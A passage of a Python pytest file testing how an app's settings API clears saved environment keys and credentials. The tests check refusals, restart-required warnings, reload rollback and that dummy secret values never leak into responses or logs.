    client, agent, token, _provider = _container_client(monkeypatch, tmp_path, app)
    before = runtime.read_bytes()
    real_read_text = Path.read_text

    def unreadable(self, *args, **kwargs):
        if self == runtime:
            raise PermissionError("denied")
        return real_read_text(self, *args, **kwargs)

    monkeypatch.setattr(Path, "read_text", unreadable)

    response = client.delete("/settings/env/OPENAI_API_KEY", headers=_auth(token))

    assert response.status_code == 400
    assert response.json()["detail"] == f"Could not read {runtime}. Nothing was changed."
    assert DUMMY_434 not in response.text
    assert runtime.read_bytes() == before
    assert os.environ["OPENAI_API_KEY"] == f"sk-{DUMMY_434}"
    assert agent.graph_rebuilds == []


def test_a_read_failure_after_the_write_completes_the_clear(
    container_shape, tmp_path: Path, monkeypatch
):
    # #435 Phase A review: the S4 400 is for the race BEFORE the write. Once
    # the replace has dropped the key, a failed re-read must not undo the
    # process half: the api follows the file (the value set elsewhere, the
    # agent re-bound), and the reply says cleared, never "Nothing was
    # changed" and never a bare 500 that leaves the app's copy in force.
    app, runtime, boot = container_shape
    boot(f"OPENAI_API_KEY=sk-{DUMMY_434}\n", OPENAI_API_KEY=f"cpx-{DUMMY_434}")
    client, agent, token, _provider = _container_client(monkeypatch, tmp_path, app)
    real_read_text = Path.read_text

    def unreadable_once_written(self, *args, **kwargs):
        if self == runtime and b"OPENAI_API_KEY" not in self.read_bytes():
            raise PermissionError("denied")
        return real_read_text(self, *args, **kwargs)

    monkeypatch.setattr(Path, "read_text", unreadable_once_written)
    server = TestClient(client.app, raise_server_exceptions=False)

    response = server.delete("/settings/env/OPENAI_API_KEY", headers=_auth(token))

    assert response.status_code == 200
    body = response.json()
    assert body["cleared"] == "OPENAI_API_KEY"
    assert body["source"] == "elsewhere"
    assert "Nothing was changed" not in response.text
    assert DUMMY_434 not in response.text
    assert b"OPENAI_API_KEY" not in runtime.read_bytes()
    assert os.environ["OPENAI_API_KEY"] == f"cpx-{DUMMY_434}"
    assert agent.settings.openai_api_key == f"cpx-{DUMMY_434}"
    assert agent.graph_rebuilds == ["sync", "async"]


def test_a_line_the_writer_cannot_parse_is_reported_not_claimed_cleared(
    container_shape, tmp_path: Path, monkeypatch
):
    app, runtime, boot = container_shape
    boot(f"export OPENAI_API_KEY=sk-{DUMMY_434}\n", OPENAI_API_KEY=f"cpx-{DUMMY_434}")
    client, _agent, token, _provider = _container_client(monkeypatch, tmp_path, app)

    response = client.delete("/settings/env/OPENAI_API_KEY", headers=_auth(token))

    assert response.status_code == 409
    assert "not in KEY=value form" in response.json()["detail"]
    assert DUMMY_434 not in response.text
    assert os.environ["OPENAI_API_KEY"] == f"sk-{DUMMY_434}"


def test_both_command_shapes_clear_the_same_way(container_shape, tmp_path: Path, monkeypatch):
    """In-process (CommandBackendClient) and HTTP (CommandHttpClient over the
    DELETE route) run one applier, so the same command gives the same answer
    and the same end state (the TurnExecutor two-shape rule)."""
    import httpx

    from nymeria.core.command_service import (
        CommandBackendClient,
        CommandContext,
        CommandHttpClient,
        CommandService,
        _CommandBackendUser,
    )

    app, runtime, boot = container_shape
    file_text = f"# app\nOPENAI_API_KEY=sk-{DUMMY_434}\nLLM_MODEL=kept\n"
    env = {"OPENAI_API_KEY": f"cpx-{DUMMY_434}"}
    ctx = CommandContext(
        user_id="admin", thread_id=None, actor="user", surface="cli", is_admin=True
    )

    boot(file_text, **env)
    settings = FakeSettings(project_root=app, data_dir=tmp_path)
    provider = FakeSettingsProvider(settings)
    _settle(provider)
    backend = CommandBackendClient(
        FakeAgent(tmp_path), user=_CommandBackendUser(id="admin", role="admin"),
        settings_fn=provider,
    )
    in_process = asyncio.run(
        CommandService().execute(ctx, "/settings clear OPENAI_API_KEY", api=backend)
    )
    in_process_state = (runtime.read_text(encoding="utf-8"), os.environ["OPENAI_API_KEY"])

    boot(file_text, **env)
    client, _agent, token, _provider = _container_client(monkeypatch, tmp_path, app)

    async def over_http():
        http = CommandHttpClient("http://api.test", token, use_act_as=False)
        http._client = httpx.AsyncClient(
            transport=httpx.ASGITransport(app=client.app), base_url="http://api.test"
        )
        try:
            return await CommandService().execute(
                ctx, "/settings clear OPENAI_API_KEY", api=http
            )
        finally:
            await http.aclose()

    over_wire = asyncio.run(over_http())
    over_wire_state = (runtime.read_text(encoding="utf-8"), os.environ["OPENAI_API_KEY"])

    assert in_process.success is True and over_wire.success is True
    assert in_process.markdown == over_wire.markdown
    assert "OPENAI_DIRECT_API_KEY" in in_process.markdown
    assert DUMMY_434 not in in_process.markdown
    assert in_process_state == over_wire_state == ("# app\nLLM_MODEL=kept\n", f"cpx-{DUMMY_434}")


def test_api_startup_logs_a_warning_for_a_shadowed_credential(
    container_shape, tmp_path: Path, monkeypatch, caplog
):
    import logging

    app, _runtime, boot = container_shape
    boot(
        f"OPENAI_API_KEY=sk-{DUMMY_434}\nUSER_TIMEZONE=Australia/Sydney\n",
        OPENAI_API_KEY=f"cpx-{DUMMY_434}",
        USER_TIMEZONE="UTC",
    )
    client, _agent, _token, _provider = _container_client(monkeypatch, tmp_path, app)

    # Only the hook under test: the other startup handlers want a real
    # Settings, which this fake is not.
    from fastapi import FastAPI

    app_obj = client.app
    assert isinstance(app_obj, FastAPI)
    [hook] = [
        handler
        for handler in app_obj.router.on_startup
        if getattr(handler, "__name__", "") == "_log_runtime_settings_file"
    ]
    with caplog.at_level(logging.INFO, logger="nymeria.triggers.api"):
        asyncio.run(hook())

    records = [r for r in caplog.records if r.name == "nymeria.triggers.api"]
    info = [r.getMessage() for r in records if r.levelno == logging.INFO]
    warnings = [r.getMessage() for r in records if r.levelno == logging.WARNING]
    assert any("USER_TIMEZONE" in line for line in info)
    assert len(warnings) == 1
    assert "OPENAI_API_KEY (credential)" in warnings[0]
    assert "USER_TIMEZONE" not in warnings[0]
    assert all(DUMMY_434 not in r.getMessage() for r in records)


# -- #434 review fixes --------------------------------------------------------


def test_clearing_a_boot_captured_key_says_a_restart_is_needed(
    container_shape, tmp_path: Path, monkeypatch
):
    # EMBEDDING_PROVIDER is baked into each cached MemoryIndex: the value set
    # elsewhere is back in the process, but not in effect until a restart, and
    # the reply has to say so rather than read as done.
    app, runtime, boot = container_shape
    boot("EMBEDDING_PROVIDER=openai\nLLM_MODEL=kept\n", EMBEDDING_PROVIDER="local")
    client, agent, token, _provider = _container_client(monkeypatch, tmp_path, app)

    response = client.delete("/settings/env/EMBEDDING_PROVIDER", headers=_auth(token))

    assert response.status_code == 200
    body = response.json()
    assert body["restart_required"] is True
    assert body["source"] == "elsewhere"
    assert body["message"].endswith("(restart required to take effect: /restart api)")
    assert os.environ["EMBEDDING_PROVIDER"] == "local"
    assert agent.settings.embedding_provider == "local"
    assert runtime.read_text(encoding="utf-8") == "LLM_MODEL=kept\n"


def test_clearing_a_key_no_settings_write_reaches_says_a_restart_is_needed(
    container_shape, tmp_path: Path, monkeypatch
):
    # The reload path's rule (#434 delta review): a field outside the PATCH
    # register (CORS, the port, the database) was never designed to hot-apply,
    # so a clear that moves one says restart, the way a reload that moves one
    # does. CORS_ORIGINS is captured by the middleware when the app is built.
    from nymeria.api.schemas.settings import server_settings_env_mapping

    assert "cors_origins" not in server_settings_env_mapping()
    app, runtime, boot = container_shape
    boot(
        "CORS_ORIGINS=https://saved.example\nLLM_MODEL=kept\n",
        CORS_ORIGINS="https://compose.example",
    )
    client, _agent, token, _provider = _container_client(monkeypatch, tmp_path, app)

    response = client.delete("/settings/env/CORS_ORIGINS", headers=_auth(token))

    assert response.status_code == 200
    body = response.json()
    assert body["source"] == "elsewhere"
    assert body["restart_required"] is True
    assert body["message"].endswith("(restart required to take effect: /restart api)")
    assert os.environ["CORS_ORIGINS"] == "https://compose.example"
    assert runtime.read_text(encoding="utf-8") == "LLM_MODEL=kept\n"


def test_a_restart_needing_clear_is_a_warning_through_the_real_applier(
    container_shape, tmp_path: Path, monkeypatch
):
    """The command level end to end (in-process shape, real applier): a value
    that is not live until a restart is not a plain success tick."""
    from nymeria.core.command_service import (
        CommandBackendClient,
        CommandContext,
        CommandService,
        _CommandBackendUser,
    )

    app, _runtime, boot = container_shape
    boot("EMBEDDING_PROVIDER=openai\n", EMBEDDING_PROVIDER="local")
    provider = FakeSettingsProvider(FakeSettings(project_root=app, data_dir=tmp_path))
    _settle(provider)
    backend = CommandBackendClient(
        FakeAgent(tmp_path), user=_CommandBackendUser(id="admin", role="admin"),
        settings_fn=provider,
    )
    ctx = CommandContext(
        user_id="admin", thread_id=None, actor="user", surface="cli", is_admin=True
    )

    result = asyncio.run(
        CommandService().execute(ctx, "/settings clear embedding_provider", api=backend)
    )

    assert result.success is True
    assert result.level == "warning"
    assert "Cleared EMBEDDING_PROVIDER" in result.markdown
    assert "/restart api" in result.markdown


def test_clearing_a_saved_anthropic_key_names_its_direct_slot(
    container_shape, tmp_path: Path, monkeypatch
):
    # The same shared/direct split as OpenAI: the wizard's CLIProxy branch
    # writes the gatekeeper to ANTHROPIC_API_KEY, the real key lives in
    # ANTHROPIC_DIRECT_API_KEY.
    app, _runtime, boot = container_shape
    boot(
        f"ANTHROPIC_API_KEY=sk-ant-{DUMMY_434}\n",
        ANTHROPIC_API_KEY=f"cpx-{DUMMY_434}",
    )
    client, _agent, token, _provider = _container_client(monkeypatch, tmp_path, app)

    response = client.delete("/settings/env/ANTHROPIC_API_KEY", headers=_auth(token))

    body = response.json()
    assert body["credential"] is True
    assert body["direct_slot"] == "ANTHROPIC_DIRECT_API_KEY"
    assert "/settings set ANTHROPIC_DIRECT_API_KEY <key>" in body["message"]
    assert DUMMY_434 not in response.text
    assert os.environ["ANTHROPIC_API_KEY"] == f"cpx-{DUMMY_434}"


def test_an_unknown_key_is_named_only_once_the_file_shows_it_is_a_line(
    container_shape, tmp_path: Path, monkeypatch
):
    # A well-shaped key that is no setting may be a pasted account token: the
    # refusal must not hand it back. A stale line the file really holds is
    # still clearable, and then it is named (it came from the file).
    app, runtime, boot = container_shape
    boot("NYMERIA_T434_STALE=x\nLLM_MODEL=kept\n")
    client, _agent, token, _provider = _container_client(monkeypatch, tmp_path, app)
    before = runtime.read_bytes()

    pasted = client.delete("/settings/env/nym_abc434tok", headers=_auth(token))
    known = client.delete("/settings/env/OPENAI_API_KEY", headers=_auth(token))

    assert pasted.status_code == 404
    assert pasted.json()["detail"].startswith("That key is not saved in the app")
    assert "abc434tok" not in pasted.text.lower()
    assert known.status_code == 404
    assert known.json()["detail"].startswith("OPENAI_API_KEY is not saved in the app")
    assert runtime.read_bytes() == before

    stale = client.delete("/settings/env/nymeria_t434_stale", headers=_auth(token))

    assert stale.status_code == 200
    assert stale.json()["cleared"] == "NYMERIA_T434_STALE"
    assert stale.json()["field"] is None
    assert runtime.read_text(encoding="utf-8") == "LLM_MODEL=kept\n"


def test_a_rejected_reload_leaves_the_baseline_it_found(
    container_shape, tmp_path: Path, monkeypatch
):
    """A reload that rolls back (here a 400 for an invalid value) restores what
    the loader recorded too, not only the environment: otherwise the baseline
    keeps the REJECTED root-file value and a later clear restores that."""
    from nymeria.config import settings as settings_mod

    app, _runtime, boot = container_shape
    (app / "config.env").write_text(f"OPENAI_API_KEY=cpx-{DUMMY_434}-root\n", encoding="utf-8")
    boot(f"OPENAI_API_KEY=sk-{DUMMY_434}-app\n", OPENAI_API_KEY=None)
    client, _agent, token, _provider = _container_client(monkeypatch, tmp_path, app)
    (app / "config.env").write_text(
        f"OPENAI_API_KEY=cpx-{DUMMY_434}-rejected\nTWITCH_BUFFER_SIZE=10\n", encoding="utf-8"
    )

    reload = client.post("/settings/reload", headers=_auth(token))

    assert reload.status_code == 400
    assert settings_mod.runtime_settings_baseline("OPENAI_API_KEY") == f"cpx-{DUMMY_434}-root"
    cleared = client.delete("/settings/env/OPENAI_API_KEY", headers=_auth(token))
    assert cleared.status_code == 200
    assert os.environ["OPENAI_API_KEY"] == f"cpx-{DUMMY_434}-root"


def _clear_over_both_shapes(app: Path, tmp_path: Path, monkeypatch, command: str):
    """Run one `/settings clear` through the in-process client and through the
    HTTP client over the real DELETE route. Returns both results and every
    request the HTTP shape sent."""
    from nymeria.core.command_service import (
        CommandBackendClient,
        CommandContext,
        CommandHttpClient,
        CommandResult,
        CommandService,
        _CommandBackendUser,
    )

    ctx = CommandContext(
        user_id="admin", thread_id=None, actor="user", surface="cli", is_admin=True
    )
    provider = FakeSettingsProvider(FakeSettings(project_root=app, data_dir=tmp_path))
    _settle(provider)
    backend = CommandBackendClient(
        FakeAgent(tmp_path), user=_CommandBackendUser(id="admin", role="admin"),
        settings_fn=provider,
    )
    in_process = asyncio.run(CommandService().execute(ctx, command, api=backend))

    client, _agent, token, _provider = _container_client(monkeypatch, tmp_path, app)
    sent: list[httpx.Request] = []
    asgi = httpx.ASGITransport(app=client.app)

    class _Recording(httpx.AsyncBaseTransport):
        async def handle_async_request(self, request: httpx.Request) -> httpx.Response:
            sent.append(request)
            return await asgi.handle_async_request(request)

    async def over_http() -> CommandResult:
        http = CommandHttpClient("http://api.test", token, use_act_as=False)
        http._client = httpx.AsyncClient(transport=_Recording(), base_url="http://api.test")
        try:
            return await CommandService().execute(ctx, command, api=http)
        finally:
            await http.aclose()

    over_wire: CommandResult = asyncio.run(over_http())
    return in_process, over_wire, sent


@pytest.mark.parametrize(
    "case, command, expected",
    [
        ("not saved", "/settings clear LLM_MODEL", "LLM_MODEL is not saved in the app"),
        ("no runtime file", "/settings clear OPENAI_API_KEY", "nothing there overrides"),
        ("pasted value", f"/settings clear sk-{DUMMY_434}-pasted", "not a setting name"),
    ],
)
def test_both_command_shapes_refuse_the_same_way(
    container_shape, tmp_path: Path, monkeypatch, case, command, expected
):
    """Refusals render identically through both TurnExecutor shapes, and a
    value pasted where the key goes never leaves the HTTP client as a URL."""
    app, runtime, boot = container_shape
    boot(f"OPENAI_API_KEY=sk-{DUMMY_434}\n", OPENAI_API_KEY=f"cpx-{DUMMY_434}")
    if case == "no runtime file":
        monkeypatch.delenv("NYMERIA_SETTINGS_FILE")
    before = runtime.read_bytes()

    in_process, over_wire, sent = _clear_over_both_shapes(app, tmp_path, monkeypatch, command)

    assert in_process.success is False and over_wire.success is False
    assert in_process.markdown == over_wire.markdown
    assert expected in in_process.markdown
    assert DUMMY_434 not in in_process.markdown
    assert runtime.read_bytes() == before
    assert os.environ["OPENAI_API_KEY"] == f"sk-{DUMMY_434}"
    if case == "pasted value":
        assert sent == []
    else:
        assert [request.method for request in sent] == ["DELETE"]


def test_a_multi_line_value_saved_in_a_container_boots_back_whole(
    container_shape, tmp_path: Path, monkeypatch
):
    # #156 on the container shapes: the write lands in the runtime settings
    # file (#254), one line per key, and the boot load decodes it back to the
    # original string with real newlines.
    from nymeria.config import settings as settings_mod

    app, runtime, boot = container_shape
    boot("LLM_MODEL=kept\n", TWITCH_SYSTEM_PROMPT="booted")
    client, _agent, token, _provider = _container_client(monkeypatch, tmp_path, app)

    response = client.patch(
        "/settings", headers=_auth(token), json={"twitch_system_prompt": _IT38_PROMPT}
    )

    assert response.status_code == 200
    assert not (app / ".env").exists()
    assert len(runtime.read_text(encoding="utf-8").splitlines()) == 2
    monkeypatch.delenv("TWITCH_SYSTEM_PROMPT")
    settings_mod.reset_env_loading_state_for_tests()
    settings_mod.load_env_files_into_environ(force=True)
    assert os.environ["TWITCH_SYSTEM_PROMPT"] == _IT38_PROMPT
    assert os.environ["LLM_MODEL"] == "kept"
